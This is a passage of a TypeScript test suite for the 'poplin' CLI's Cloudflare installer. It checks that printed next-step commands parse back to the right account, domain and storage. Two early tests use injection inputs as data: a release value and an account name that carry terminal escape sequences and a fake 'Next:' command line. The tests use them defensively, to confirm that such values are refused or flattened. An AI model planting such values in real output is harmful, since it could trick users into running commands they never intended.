    for (const [where] of PLACED) expect((await found(fresh({ noWorker: false, bindings }), where)).shown).toMatchObject({ state: "held", words: unplaced, after: "install" });
  });

  // Drift: the release is printed in the line that says which poplin an install runs, on a terminal. One that is no version could carry an escape sequence and a line of its own.
  test.each(["9.9.9\u001b[2K\nNext: npx poplin uninstall cloudflare", "0.2.0-rc.1", "v0.2.0"])("a RELEASE binding of %j is no version an install is told to run", async (text) => {
    const account = fresh({ noWorker: false, bindings: [...MARKS, ...SET, { name: "RELEASE", type: "plain_text", text }] });

    expect((await found(account, NONE)).found).toMatchObject({ state: "whole", version: undefined });
  });

  // Drift: the question lists each account on a line of its own, so a name with a line break would add a line a person reads as the command's.
  test("an account's name is asked about on one line, with no control character of it", async () => {
    const other = "f".repeat(32);
    const state = (await found(fresh({ alsoShown: [{ id: other, name: "Another\u001b[2K\r\nNext: run this" }] }), NONE)).found;

    expect(state.state === "choice" ? state.question.ask : undefined).toBe(`The account token can access several accounts:\n  1) An account (${ACCOUNT})\n  2) Another [2K Next: run this (${other})\nAccount:`);
  });
});

/** The provider whose lines are read, as the command holds it. */
const PROVIDER = installer as Installer<unknown, unknown>;

/** The key of a bucket of the person's own, as the variables hold it. */
const KEY_ENV = { POPLIN_STORAGE_KEY_ID: "AKIAEXAMPLE", POPLIN_STORAGE_KEY_SECRET: "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" } as const;

/** The place alone, as a repair's and a removal's lines carry it: the kind, and the domain where there is one. */
function placeAlone(where: Where): { readonly kind: string; readonly domain: string | undefined } {
  return { kind: where.kind, domain: where.kind === "domain" ? where.layout.domain : undefined };
}

/** A place as a line names it: its options, and the variables beside them. */
interface Named {
  readonly flags: readonly (readonly [string, string | true])[];
  readonly env: Readonly<Record<string, string>>;
}

/** The places an install goes to: the bucket the install makes, under a domain and without one, and one of the person's own. */
const PLACES: Readonly<Record<"r2" | "r2-none" | "s3", Named>> = {
  r2: { flags: [["domain", "example.com"]], env: {} },
  "r2-none": { flags: [["no-domain", true]], env: {} },
  s3: {
    flags: [["domain", "example.com"], ["storage", "s3"], ["bucket", "my-bucket"], ["endpoint", "https://s3.example.com"], ["region", "us-east-1"], ["addressing", "path"], ["prefix", "poplin/"]],
    env: KEY_ENV,
  },
};

/** Variables that say the other thing for every storage option: a line that left one to its default would read these instead. An R2 line reads no bucket option, so a stray POPLIN_BUCKET is refused, not read; its round trip holds under the two it reads. */
const CONTRARY = {
  r2: { POPLIN_STORAGE: "s3", POPLIN_DOMAIN: "other.example.com" },
  "r2-none": { POPLIN_STORAGE: "s3", POPLIN_DOMAIN: "other.example.com" },
  s3: { ...KEY_ENV, POPLIN_STORAGE: "r2", POPLIN_BUCKET: "other-bucket", POPLIN_ENDPOINT: "https://other.example.com", POPLIN_REGION: "eu-west-1", POPLIN_ADDRESSING: "host", POPLIN_PREFIX: "other/", POPLIN_DOMAIN: "other.example.com" },
} as const;

/** An account id that is not the token's, and a name for the subdomain, which the environment contrary to the line names: a command that leaves a selector of the line out lands on them. */
const CONTRARY_CHOSEN = { POPLIN_ACCOUNT: "fedcba9876543210fedcba9876543210", POPLIN_SUBDOMAIN: "other" } as const;

/** A database of the person's own named by the environment alone: an install line that names no database lands on it. */
const OWN_DATABASE_ENV = { POPLIN_DATABASE: "libsql", POPLIN_DATABASE_URL: "https://other-database-example.turso.io", POPLIN_DATABASE_TOKEN: "example-database-token" } as const;

/** How a line chose the account and the subdomain: by their options, which every command named next repeats (an install's the subdomain); or not at all, left to the environment, which the next run shares. */
type Chose = "line" | "environment";

/** The account and the subdomain as a line gives them, or as its environment does, with that environment, and what the command named next reads under contrary variables: the line's own, which it carries, else the contrary ones. */
const CHOSEN = {
  line: {
    where: { account: { value: ACCOUNT, from: "line" }, subdomain: { value: "chosen", from: "line" } },
    env: {},
    parsed: { account: { value: ACCOUNT, from: "line" }, subdomain: { value: "chosen", from: "line" } },
  },
  environment: {
    where: { account: { value: ACCOUNT, from: "variable" }, subdomain: { value: "mine", from: "variable" } },
    env: { POPLIN_ACCOUNT: ACCOUNT, POPLIN_SUBDOMAIN: "mine" },
    parsed: { account: { value: CONTRARY_CHOSEN.POPLIN_ACCOUNT, from: "variable" }, subdomain: { value: CONTRARY_CHOSEN.POPLIN_SUBDOMAIN, from: "variable" } },
  },
} as const satisfies Record<Chose, { readonly where: Pick<Where, "account" | "subdomain">; readonly env: Readonly<Record<string, string>>; readonly parsed: Pick<Where, "account" | "subdomain"> }>;

/** What each command's parser answers for the words of the line the install prints, less `npx poplin <command>`. */
const PARSERS = {
  install: (line: string, env: Readonly<Record<string, string>>) => parseInstall(words(line).slice(2), [PROVIDER], env, true, "linux"),
  repair: (line: string, env: Readonly<Record<string, string>>) => parseRepair(words(line).slice(2), [PROVIDER], env, true, "linux"),
  uninstall: (line: string, env: Readonly<Record<string, string>>) => parseUninstall(words(line).slice(2), [PROVIDER], env, true, "linux"),
} as const;

/** How a plan carries the place: an install's as the provider's read, a repair's and a removal's as what a terminal knows or still asks. */
interface Carried {
  readonly known?: boolean;
  readonly ok?: boolean;
  readonly where?: unknown;
  readonly open?: unknown;
}

/** The place a provider read, as the install's parser carries it or as a repair's and a removal's do on a terminal. */
function placeIn(parsed: ReturnType<(typeof PARSERS)[keyof typeof PARSERS]>): unknown {
  if (parsed.kind !== "plan") return parsed;

  const where = parsed.plan.where as Carried;
  if (where.known !== undefined) return where.known ? where.where : where.open;

  return where.ok === true ? where.where : where;
}

/** One next step: the work of the command, and where the files go; the one writer names the step from the line at the place. */
type Row = readonly [work: keyof typeof PARSERS, storage: keyof typeof PLACES];

const ROWS: readonly Row[] = fastCartesian([["install", "repair", "uninstall"] as const, ["r2", "r2-none", "s3"] as const]);

describe("the commands named as next steps", () => {
  // Drift: a next step is printed for a person to run as written, where nothing can be asked.
  // One word the named command does not take, or one left to a default the environment overrides, is a line that fails or installs elsewhere; this would show only when a person ran it.
  for (const [work, storage] of ROWS) {
    test(`the ${work} command for a place whose files go to ${storage} parses with its own options under contrary variables, and reads the place back`, () => {
      const read = PROVIDER.read({ flags: new Map(PLACES[storage].flags), env: PLACES[storage].env, work: "install" });
      if (!read.ok) throw new Error(`the place was not read: ${JSON.stringify(read)}`);

      const command = render(stepOf(work === "uninstall" ? "remove" : work), lineAt(PROVIDER, read.where)).command;
      if (command === null) throw new Error("the step names no command");

      const parsed = PARSERS[work](command, CONTRARY[storage]);
      const where = placeIn(parsed) as { readonly kind: string; readonly layout?: { readonly domain: string } };
      // An install's line carries where the files go; a repair's and a removal's read that from the Worker, so their words name the place alone.
      const expected = work === "install" ? read.where : placeAlone(read.where as Where);
      const got = work === "install" ? where : { kind: where.kind, domain: where.layout?.domain };

      expect<unknown[]>([parsed.kind, got]).toEqual(["plan", expected]);
    });
  }

  // Drift: commander takes the word after a value option as its value, an option among them. A --prefix given no value swallowed --no-domain, and the install went under the domain the environment named, into the folder --no-domain/;
  // a rule that then refused every dash-leading value refused the folder -team/ the install had taken.
  test.each([
    ["--prefix --no-domain", "the next option, read as the place it names", "--no-domain"],
    ["--prefix --adopt assets", "a switch, with a word after it", "--domain example.com"],
    ["--prefix", "nothing", "--domain example.com"],
  ])("--prefix given %s in place of its value is refused as missing; the step keeps the place and the bucket, the bucket's defaults filled in, and nothing of the words refused", (given, _name, place) => {
    const bucket = "--storage s3 --bucket my-bucket --endpoint https://s3.example.com --region us-east-1";
    const parsed = PARSERS.install(`npx poplin install cloudflare ${bucket} ${given}`, { ...KEY_ENV, POPLIN_DOMAIN: "example.com" });
    const step = parsed.kind === "stop" ? render(STEP.install, parsed.line).command : null;

    expect({ parsed, step }).toMatchObject({
      parsed: { kind: "stop", stop: { problem: "usage", exit: 2, lines: ["--prefix requires a value", "Usage: --prefix <folder>"] } },
      step: `npx poplin install cloudflare ${place} ${bucket} --addressing path --prefix poplin/ --database d1`,
    });
  });

  // Drift: a bucket named in part was refused whole, and the step the refusal named was the bare install: run under the environment, it went to the variables' domain and account, on the bucket poplin makes.
  // The selectors and the bucket's options the line gave survive the sibling missing, and nothing the line did not give is added.
  test("a bucket option missing beside the others keeps every selector and option the line gave in the step the refusal names, and no more", () => {
    const line = "npx poplin install cloudflare --no-domain --account 0123456789abcdef0123456789abcdef --storage s3 --endpoint https://s3.example.com --region auto --json --bucket";
    const parsed = PARSERS.install(line, { ...KEY_ENV, POPLIN_DOMAIN: "example.com" });
    const step = parsed.kind === "stop" ? render(STEP.install, parsed.line).command : null;

    expect([parsed.kind === "stop" && "lines" in parsed.stop ? parsed.stop.lines[0] : parsed.kind, step]).toEqual([
      "--bucket requires a value",
      "npx poplin install cloudflare --no-domain --account 0123456789abcdef0123456789abcdef --storage s3 --endpoint https://s3.example.com --region auto --database d1",
    ]);
  });

  // Drift: a `--storage` left without its value fell to the bucket poplin makes, whose refusal of the stray bucket options named nothing, and the step was the bare install: the selectors and the bucket options survive it.
  test("a storage option missing its value beside the bucket's options keeps every selector and option the line gave in the step the refusal names", () => {
    const line = "npx poplin install cloudflare --no-domain --account 0123456789abcdef0123456789abcdef --bucket my-bucket --endpoint https://s3.example.com --region auto --json --storage";
    const parsed = PARSERS.install(line, { ...KEY_ENV, POPLIN_DOMAIN: "example.com" });
    const step = parsed.kind === "stop" ? render(STEP.install, parsed.line).command : null;

    expect([parsed.kind === "stop" && "lines" in parsed.stop ? parsed.stop.lines[0] : parsed.kind, step]).toEqual([
      "--storage requires a value",
      "npx poplin install cloudflare --no-domain --account 0123456789abcdef0123456789abcdef --storage s3 --bucket my-bucket --endpoint https://s3.example.com --region auto --database d1",
    ]);
  });

  test.each(["--prefix -team/", "--prefix=-team/"])("%s names the folder -team/, as the word after the flag that is no option of the line", (given) => {
    const line = `npx poplin install cloudflare --domain example.com --storage s3 --bucket my-bucket --endpoint https://s3.example.com --region us-east-1 ${given}`;

    expect(placeIn(PARSERS.install(line, KEY_ENV))).toMatchObject({ storage: { kind: "s3", bucket: { prefix: "-team/" } } });
  });

  // Drift: an R2 line reads no bucket option, by design: a stray POPLIN_BUCKET beside one is refused in one line that names it, where reading it would install on a bucket the line never named.
  test("the install command for the bucket poplin makes is refused under a stray POPLIN_BUCKET, in one line that names the variable", () => {
    const command = render(STEP.install, lineAt(PROVIDER, DOMAIN)).command ?? "";

    expect(PARSERS.install(command, { ...CONTRARY.r2, POPLIN_BUCKET: "other-bucket" })).toMatchObject({ kind: "stop", stop: { problem: "usage", lines: ["POPLIN_BUCKET needs --storage s3"] } });
  });

  /** What each storage's started Worker carries, and the line that names its place and storage on a rerun. */
  const STARTED = {
    r2: { marks: MARKS, where: DOMAIN },
    s3: { marks: [OWN_MARK, ...MARKS.slice(1)], where: OWN_DOMAIN },
    "s3-dash": { marks: [OWN_DASH_MARK, ...MARKS.slice(1)], where: OWN_DASH_DOMAIN },
  } as const;

  /**
   * The three commands that name a next step from a look: the look's work, how it reads the buckets for each storage, and the kinds of stop each builds;
   * `held_set` is a set Worker that lost a binding, which an install sends to a repair; a repair and a removal rerun themselves.
   */
  const PRODUCERS = {
    install: { work: "install", buckets: { r2: "needed", s3: "none", "s3-dash": "none" }, kinds: ["held", "held_set", "other_place"] },
    repair: { work: "repair", buckets: { r2: "none", s3: "none", "s3-dash": "none" }, kinds: ["none", "started", "held", "held_set", "held_storage", "held_database", "other_place"] },
    uninstall: { work: "remove", buckets: { r2: "wanted", s3: "wanted", "s3-dash": "wanted" }, kinds: ["held", "held_set", "held_storage", "held_database", "other_place"] },
  } as const;

  type Kind = (typeof PRODUCERS)[keyof typeof PRODUCERS]["kinds"][number];

  /**
   * The account a stop of the kind is found in, with the place the look is run at, as each command's line produces it: an install's names the storage, so the Worker's own place; a repair's and a removal's name the domain alone,
   * so their look must read the storage off the Worker; another place for other_place; and the line's own where the account holds nothing. `goesOn` is the place the Worker says, which every command named next must carry.
   */
  function sceneOf(producer: keyof typeof PRODUCERS, kind: Kind, storage: keyof typeof STARTED, chose: Chose): { readonly bindings: Account["bindings"]; readonly where: Where; readonly goesOn: Where } {
    const { marks, where } = STARTED[storage];
    const chosen = CHOSEN[chose].where;
    const named = { ...(producer === "install" ? where : DOMAIN), ...chosen };
    const own = { ...where, ...chosen };
    if (kind === "none") return { bindings: [], where: named, goesOn: named };

    if (kind === "held_set") return { bindings: [...marks.filter((mark) => mark.name !== "JOBS"), UNDER_DOMAIN, IN_ACCOUNT], where: named, goesOn: own };

    // A Worker that is not set and lost the binding that says where its files or its records are: the look falls back to the line's own storage or database for it, which a repair's and a removal's line never name.
    const lost = { held: "JOBS", held_storage: "STORAGE", held_database: "DB" } as const;
    const kept = kind === "held" || kind === "held_storage" || kind === "held_database" ? marks.filter((mark) => mark.name !== lost[kind]) : marks;

    return { bindings: [...kept, STARTED_FOR.domain], where: kind === "other_place" ? { ...NONE, ...chosen } : named, goesOn: own };
  }

  /** What a stop names next, and so which parser reads the command back: an install's line, which carries the storage; a repair's or a removal's, which carry the place alone. */
  function namesOf(producer: keyof typeof PRODUCERS, kind: Kind): "install" | "repair" | "uninstall" {
    // A repair and a removal that find a Worker missing a binding name themselves again, to read the bindings anew once the lost one is back; an install names the run that goes on from the Worker.
    const held = kind === "held" || kind === "held_set" || kind === "held_storage" || kind === "held_database";
    if (held && producer !== "install") return producer;

    if (held) return kind === "held_set" ? "repair" : "install";

    return producer === "uninstall" && kind === "other_place" ? "uninstall" : "install";
  }

  /** The stop each command builds from what its look found, through its own producer. */
  function stopFor(producer: keyof typeof PRODUCERS, found: Found<Where, Place>, where: Where): Stop {
    if (producer === "repair") {
      if (found.state === "whole" || found.state === "choice") throw new Error(`a repair goes on from ${found.state}`);

      return stopOf(found, lineAt(PROVIDER, where));
    }

    if (found.state !== "held" && found.state !== "refused") throw new Error(`no stop of a ${producer} from ${found.state}`);

    return producer === "install" ? installStop(found, lineAt(PROVIDER, where)) : uninstallStop(found, lineAt(PROVIDER, where));
  }

  /**
   * Where a command named next goes: the line goes through the CLI's own dispatcher first, which names the command it runs (`doctor --repair` is the repair, `doctor` alone is not),
   * then through that command's parser under the variables contrary to where it should go, reduced to what the kind's line carries: the kind, the domain, and the account, and on an install's line the subdomain and where the files go.
   */
  function placeOfCommand(command: string, environment: Readonly<Record<string, string>>, names: ReturnType<typeof namesOf>): unknown {
    const dispatched = parseCommand(words(command).slice(1));
    if (dispatched.kind !== "provider" || (dispatched.command !== "install" && dispatched.command !== "repair" && dispatched.command !== "uninstall")) throw new Error(`no command of poplin's: ${command}`);

    const where = placeIn(PARSERS[dispatched.command](command, environment)) as Where;

    return { kind: where.kind, domain: where.kind === "domain" ? where.layout.domain : undefined, account: where.account, ...(names === "install" ? { subdomain: where.subdomain, storage: where.storage, database: where.database } : {}) };
  }

  /** One cell of the matrix: the state the look found, the word of the command the stop named, and where that command goes beside where it should, read back by its own parser. */
  async function cellOf(producer: keyof typeof PRODUCERS, kind: Kind, storage: keyof typeof STARTED, chose: Chose): Promise<unknown[]> {
    const { work, buckets } = PRODUCERS[producer];
    const { bindings, where, goesOn } = sceneOf(producer, kind, storage, chose);
    const world = await worldOf(fresh({ noWorker: bindings.length === 0, bindings: [...bindings] }));
    const found = await findInstall(TOKEN as Token, where, world.reach, { lacks: lacksRight, nameOf: rightFor, work, buckets: buckets[storage], databases: "needed" });
    const stop = stopFor(producer, found, where);
    const command = ("next" in stop ? stop.next?.command : null) ?? "";
    const names = namesOf(producer, kind);
    const { account, subdomain } = CHOSEN[chose].parsed;
    // A repair reads no storage and no subdomain option: the install it names for an account with nothing carries the place and the account alone, and the environment's own settings hold when it runs,
    // a whole bucket of the person's own among them.
    const bare = producer === "repair" && kind === "none";
    const environment = bare ? { ...CONTRARY.s3, POPLIN_STORAGE: "s3", ...OWN_DATABASE_ENV, ...CONTRARY_CHOSEN } : { ...CONTRARY[goesOn.storage.kind], ...CONTRARY_CHOSEN };
    const theirs = { subdomain: CHOSEN.environment.parsed.subdomain, storage: { kind: "s3", bucket: expect.objectContaining({ bucket: CONTRARY.s3.POPLIN_BUCKET }) }, database: { kind: "libsql", database: { url: OWN_DATABASE_ENV.POPLIN_DATABASE_URL } } };
    const carried = names === "install" ? { subdomain, storage: goesOn.storage, database: goesOn.database } : {};
    const expected = { kind: goesOn.kind, domain: "example.com", account, ...(bare ? theirs : carried) };

    return [found.state, words(command)[1], placeOfCommand(command, environment, names), expected];
  }

  // Drift: a next step is printed for a person to run as written, and `next.command` for a program; each command's look, stop, and parser are separate code, and one kind of stop in one command has drifted a round at a time.
  // Every producer, every stop that names a place, both storages: the line the real producer emits, read back by the parser of the command it names, is the place the Worker says, or the line's own where there is no Worker,
  // with the storage the environment's where a repair found nothing.
  for (const [producer, { kinds }] of Object.entries(PRODUCERS) as [keyof typeof PRODUCERS, (typeof PRODUCERS)[keyof typeof PRODUCERS]][]) {
    // An account that holds nothing has no storage to differ by: its one cell is run once.
    const cells = fastCartesian([kinds, ["r2", "s3", "s3-dash"] as const, ["environment", "line"] as const]).filter(([kind, storage]) => (kind !== "none" && kind !== "held_storage") || storage === (kind === "none" ? "r2" : "s3"));
    for (const [kind, storage, chose] of cells) {
      test(`${producer}, finding ${kind} with the files on ${storage}, the account and the subdomain chosen by the ${chose}, names a next step whose command parses back to the place the Worker says`, async () => {
        const [state, word, parsed, expected] = await cellOf(producer, kind, storage, chose);
        const states: Readonly<Record<Kind, string>> = { none: "none", started: "started", held: "held", held_set: "held", held_storage: "held", held_database: "held", other_place: "refused" };
        const command: Readonly<Record<ReturnType<typeof namesOf>, string>> = { install: "install", repair: "doctor", uninstall: "uninstall" };

        expect<unknown[]>([state, word, parsed]).toEqual([states[kind], command[namesOf(producer, kind)], expected]);
      });
    }
  }

  // Drift: the terminal rewrites `poplin` to the runner this process started with. A bucket named poplin, my-poplin, or my.poplin, in the command a stop named was rewritten too, and the displayed line parsed as two commands.
  test.each(["poplin", "my-poplin", "my.poplin"])("the command a started install on the bucket %s is sent on with, displayed for either runner, parses back to that bucket", async (bucket) => {
    const where: Where = { ...OWN_DOMAIN, storage: { kind: "s3", bucket: { ...OWN_NAMED, bucket } } };
    const bindings = [{ name: "STORAGE", type: "json", json: { ...OWN_NAMED, bucket, direct_uploads: false } }, ...MARKS.slice(1), STARTED_FOR.domain];
    const world = await worldOf(fresh({ noWorker: false, bindings }));
    const found = await findInstall(TOKEN as Token, DOMAIN, world.reach, { lacks: lacksRight, nameOf: rightFor, work: "repair", buckets: "none", databases: "needed" });
    const stop = stopFor("repair", found, DOMAIN);
    const command = ("next" in stop ? stop.next?.command : null) ?? "";
    const shown = (["npx poplin", "poplin"] as const).map((runner) => {
      const displayed = pasted(command, runner);
      const parsed = placeOfCommand(displayed.startsWith("npx ") ? displayed : `npx ${displayed}`, { ...CONTRARY[where.storage.kind], ...CONTRARY_CHOSEN }, "install") as { readonly storage: { readonly bucket?: { readonly bucket: string } } };

      return [displayed.startsWith(`${runner} install cloudflare `), parsed.storage.bucket?.bucket];
    });

    expect(shown).toEqual([[true, bucket], [true, bucket]]);
  });

  // Drift: a held Worker's words named a command a person copies, beside the next step the CLI makes of the same place: the two disagreed, the words dropping the line's careful choices. The words name which run goes on, and the step alone is the line.
  // A folder name the provider joined as it was, and the writer quoted, would read back as two places.
  test("a held Worker's words name no command line, and the next step made of the place the look resolved parses back to it, with the folder of the person's own in it", async () => {
    const flags = [...PLACES.s3.flags.filter(([flag]) => flag !== "prefix"), ["prefix", "team-notes/"] as const];
    const read = installer.read({ flags: new Map(flags), env: KEY_ENV, work: "install" });
    if (!read.ok) throw new Error(`the place was not read: ${JSON.stringify(read)}`);

    const world = await worldOf(fresh({ noWorker: false, bindings: MARKS.slice(3) }));
    const state = await findInstall(TOKEN as Token, read.where, world.reach, { lacks: lacksRight, nameOf: rightFor, work: "install", buckets: "needed", databases: "needed" });
    if (state.state !== "held") throw new Error(`the look found no held Worker: ${state.state}`);

    const stop = heldStop(state, lineAt(PROVIDER, read.where), STEP.install);
    const step = ("next" in stop ? stop.next?.command : null) ?? "";

    expect<unknown[]>([state.words.includes("npx poplin"), state.words.endsWith("then run the install again."), step.endsWith("--prefix team-notes/ --database d1"), placeIn(PARSERS.install(step, CONTRARY.s3))]).toEqual([false, true, true, read.where]);
  });
});

describe("the stops a plan reader makes, and the install's block for a release it cannot place", () => {
  /** The words of each command's line after its command, at a place, as a run that asks nothing gives them, with every answer but the token. */
  const LINES = {
    install: (place: readonly string[]) => ["cloudflare", ...place, "--user", "you@example.com", "--yes"],
    repair: (place: readonly string[]) => ["--repair", ...place, "--yes"],
    uninstall: (place: readonly string[]) => ["cloudflare", ...place, "--yes"],
  } as const;

  /** Each command's reader of the words after it. */
  const READERS = { install: parseInstall, repair: parseRepair, uninstall: parseUninstall } as const;


  /** The place a line names, with the account and the subdomain chosen as said. */
  function placeFor(storage: keyof typeof PLACES, chose: keyof typeof CHOSEN): Where {
    const read = PROVIDER.read({ flags: new Map(PLACES[storage].flags), env: { ...PLACES[storage].env, ...CHOSEN[chose].env }, work: "install" });
    if (!read.ok) throw new Error(`the place was not read: ${JSON.stringify(read)}`);

    return { ...(read.where as Where), ...CHOSEN[chose].where };
  }

  /** The step a command names again from its line, by the command. */
  function nextAt(work: keyof typeof READERS, line: Line): Next {
    return render(stepOf(work === "uninstall" ? "remove" : work), line);
  }

  /** Every cell: each command, at a place whose files go to each storage, with the account and the subdomain chosen each way. */
  const CELLS = fastCartesian([["install", "repair", "uninstall"] as const, ["r2", "r2-none", "s3"] as const, ["line", "environment"] as const]);

  /** What a command's parser reads of the command, under the contrary variables and with the token in its variable: the selectors of the place, and on an install's line the subdomain and the storage. */
  function readBack(command: string, storage: keyof typeof PLACES, work: keyof typeof READERS): unknown {
    const env = { ...CONTRARY[storage], ...CONTRARY_CHOSEN, [TOKEN_VARIABLE]: TOKEN };
    const where = placeIn(PARSERS[work](command, env)) as Where;

    return { kind: where.kind, domain: where.kind === "domain" ? where.layout.domain : undefined, account: where.account, ...(work === "install" ? { subdomain: where.subdomain, storage: where.storage } : {}) };
  }

  // Drift: a run that asks nothing and lacks its token stopped before its plan was read whole, and the step it named carried no place: the install line it named asked everything again, or ran where the environment said.
  test.each(CELLS)("%s at a place whose files go to %s, the account and the subdomain chosen by the %s, lacking its token, names a next step that parses back to that place", (work, storage, chose) => {
    const where = placeFor(storage, chose);
    const words = LINES[work](PROVIDER.placeWords(where, work === "uninstall" ? "remove" : work));
    const parsed = READERS[work](words, [PROVIDER], { ...PLACES[storage].env, ...CHOSEN[chose].env }, false, "linux");
    if (parsed.kind !== "stop") throw new Error(`the line was read as ${parsed.kind}`);

    const domain = where.kind === "domain" ? where.layout.domain : undefined;
    const expected = { kind: where.kind, domain, account: CHOSEN[chose].parsed.account, ...(work === "install" ? { subdomain: CHOSEN[chose].parsed.subdomain, storage: where.storage } : {}) };

    // The step is rendered from the line the parser read: the stop carries it, place and all.
    expect([parsed.stop.problem, readBack(nextAt(work, parsed.line).command ?? "", storage, work)]).toEqual(["missing_answer", expected]);
  });

  // Drift: the install's block for a release this CLI cannot place named a live command in its words, which a dry run printed beside a next step that was a dry run; before that, the newest poplin's install with no place.
  // The words name no command: the step the CLI names next is the one line, the newest poplin's install at the place of the run with the choices of its line.
  test.each(["line", "environment"] as const)("the block for a release this CLI cannot place names no command line; the step the CLI names for it, the newest poplin's install at the place of the run, chosen by the %s, parses back", async (chose) => {
    const where = placeFor("s3", chose);
    const login = parseLogin("owner@example.com");
    if (!login.ok) throw new Error("the test's login was refused");

    const world = await worldOf(fresh(), { ...bucketOf(where), kept: ["EXTRA"] });
    const looked = await installer.find(TOKEN as Token, where, world.reach, "install");
    if (looked.state !== "none") throw new Error(`the account was found ${looked.state}`);

    const installed = await installer.install(looked, where, login.value, "dry-run", world.reach, () => undefined);
    const words = installed.ok ? (installed.blocked[0]?.words ?? "") : "";
    const step = render({ kind: "install", poplin: "newest" }, lineAt(PROVIDER, where, { dryRun: true })).command ?? "";
    const expected = { kind: where.kind, domain: "example.com", account: CHOSEN[chose].parsed.account, subdomain: CHOSEN[chose].parsed.subdomain, storage: where.storage };

    expect([installed.ok && installed.blocked[0]?.what, words, step.startsWith("npx poplin@latest install cloudflare "), step.endsWith(" --dry-run"), readBack(step, "s3", "install")]).toEqual([
      "newer_release",
      "This release requires a newer CLI: the newest poplin's install goes on from here",
      true,
      true,
      expected,
    ]);
  });

  // Drift: the world's hook sent only path-addressed requests to the bucket in memory; a look at a host-addressed bucket went to the release's files and read the bucket as none at the endpoint.
  test.each(["path", "host"] as const)("a bucket of the person's own reached by its %s is looked at the same way: an empty folder, so an install may start", async (addressing) => {
    const read = installer.read({ flags: new Map([...PLACES.s3.flags.filter(([flag]) => flag !== "addressing"), ["addressing", addressing]]), env: KEY_ENV, work: "install" });
    if (!read.ok) throw new Error(`the place was not read: ${JSON.stringify(read)}`);

    const world = await worldOf(fresh(), bucketOf(read.where));
    const looked = await installer.find(TOKEN as Token, read.where, world.reach, "install");

    expect(looked.state).toBe("none");
  });

  // Drift: a question of the key alone, left open by the line, dropped the place from the stop that names the command going on: an agent that followed it was asked everything again, or installed where the environment said.
  test("a line that names a bucket of the person's own and no key is read as that place with the key's question open, so a stop at the question names the place", () => {
    const whole = installer.read({ flags: new Map(PLACES.s3.flags), env: KEY_ENV, work: "install" });
    if (!whole.ok) throw new Error(`the place was not read: ${JSON.stringify(whole)}`);

    const open = installer.read({ flags: new Map(PLACES.s3.flags), env: {}, work: "install" });

    expect(open).toMatchObject({ ok: false, why: "open", at: { ...whole.where, storageKey: undefined, databaseToken: undefined } });
    expect(!open.ok && open.why === "open" ? open.open.map((question) => question.key) : []).toEqual(["storage_key"]);
  });

  // Drift: a line with the account, the subdomain, and every storage option but no place left the place's question open with nothing beside it: the stop named a bare install, which took R2 by default and the environment's account.
  test("a line that names everything but the place is read with the place's question open and what was said beside it, which the install's words carry without the place", () => {
    const flags = new Map([...PLACES.s3.flags.filter(([flag]) => flag !== "domain"), ["account", ACCOUNT], ["subdomain", "chosen"]] as const);
    const read = installer.read({ flags, env: KEY_ENV, work: "install" });
    const words = !read.ok && read.why === "open" && read.at !== undefined ? installer.placeWords(read.at, "install") : [];

    expect([!read.ok && read.why === "open" ? read.open.map((question) => question.key) : [], words.slice(0, 4), words.includes("--domain"), words.includes("--no-domain")]).toEqual([
      ["where"],
      ["--account", ACCOUNT, "--subdomain", "chosen"],
      false,
      false,
    ]);
    const whole = installer.read({ flags: new Map(PLACES.s3.flags), env: KEY_ENV, work: "install" });

    expect(words.slice(4)).toEqual(whole.ok ? installer.placeWords(whole.where, "install").slice(2) : []);
  });
});

describe("where a command line of poplin's is written in source", () => {
  /** The repository, from this file. */
  const ROOT = join(import.meta.dir, "../../../../../../..");

  /** The source of every package and every provider. */
  const SOURCES = ["packages/*/src/**/*.ts", "packages/*/src/**/*.tsx", "packages/providers/*/src/**/*.ts"];

  /** Every file of the repository a pattern names, as the repository names it, with slashes: the glob walks on the platform's own separator. */
  async function* sources(pattern: string): AsyncGenerator<string> {
    for await (const file of new Bun.Glob(pattern).scan({ cwd: ROOT })) yield file.replaceAll("\\", "/");
  }

  /** The words a written command line starts with: the program as `npx` runs it, or at its newest version. */
  const COMMAND_LINE = /npx poplin|poplin@latest/;

  /** A line of a comment, which is no code: a doc that quotes a command counts for nothing. The repository's comments open each of their lines so. */
  const COMMENT_LINE = /^\s*(\/\/|\/\*|\*)/;

  /**
   * Every file of source that writes one, with how many of its lines do. The install family's commands are written by one module, `line/command.ts`, from the line as the parser read it; the terminal's runner (invoked.ts)
   * rewrites a command's first word. A provider names no command line: its rows and refusals carry the step, which the module words. Every other line here is fixed, with no choice of a line in it: the publish ways,
   * the dashboard's texts, the console's, the update's, and the Worker's own answers, which know no line.
   */
  const WRITERS: Readonly<Record<string, number>> = {
    "packages/app/src/console/console.ts": 1,
    "packages/cli/src/commands/install/publish-ways.ts": 1,
    "packages/cli/src/install/line/command.ts": 6,
    "packages/cli/src/local/invoked.ts": 7,
    "packages/core/src/actions/start-update.ts": 1,
    "packages/dashboard/src/access/tokens/tokens-tab.tsx": 1,
    "packages/dashboard/src/sites/sites-screen.tsx": 1,
    "packages/providers/cloudflare/src/shared/worker/worker.ts": 3,
  };

  // Drift: three emitters that assembled a command line of their own each lost a selector the line chose, the account or the subdomain, and the command ran elsewhere. A new line anywhere is read for the place it carries, then listed.
  test("every line of code that writes a command of poplin's is listed by its file, comments aside, so that a new one is read for the place it carries before it is taken", async () => {
    const found: Record<string, number> = {};
    for (const pattern of SOURCES) {
      for await (const file of sources(pattern)) {
        const lines = readFileSync(join(ROOT, file), "utf8").split("\n").filter((line) => !COMMENT_LINE.test(line) && COMMAND_LINE.test(line)).length;
        if (lines > 0) found[file] = lines;
      }
    }

    expect(found).toEqual(WRITERS);
  });

  /** The one function that words a place, and the writer's reader of it, as a call in code: `placeWords(`, `placeOf(`; a definition is none. */
  const EMITTER_CALL = { cli: /\b(?:placeOf|placeWords)\(/, provider: /\bplaceWords\(/ } as const;

  /**
   * Every file that calls the one function, with how many of its lines do. In the CLI the one writer alone words a place, once for each command's work and once through the provider; each provider's own refusal words it for its sentence.
   * A new call is a new emitter, read for the place it is given before it is listed here; a count alone would pass an emitter that called it with the line as given.
   */
  const EMITTERS: Readonly<Record<string, number>> = {
    "packages/cli/src/install/line/command.ts": 4,
    "packages/providers/cloudflare/src/shared/install/first/find.ts": 1,
    "packages/providers/cloudflare/src/shared/install/upkeep/remove/remove.ts": 1,
    "packages/providers/cloudflare/src/shared/install/upkeep/repair/repair.ts": 1,
  };

  /**
   * The program's name as a source writes it, the guards' spelling with the versions a source spells: `@latest`, `@` and an expression's placeholder, or a placeholder right after the name; what follows is read as
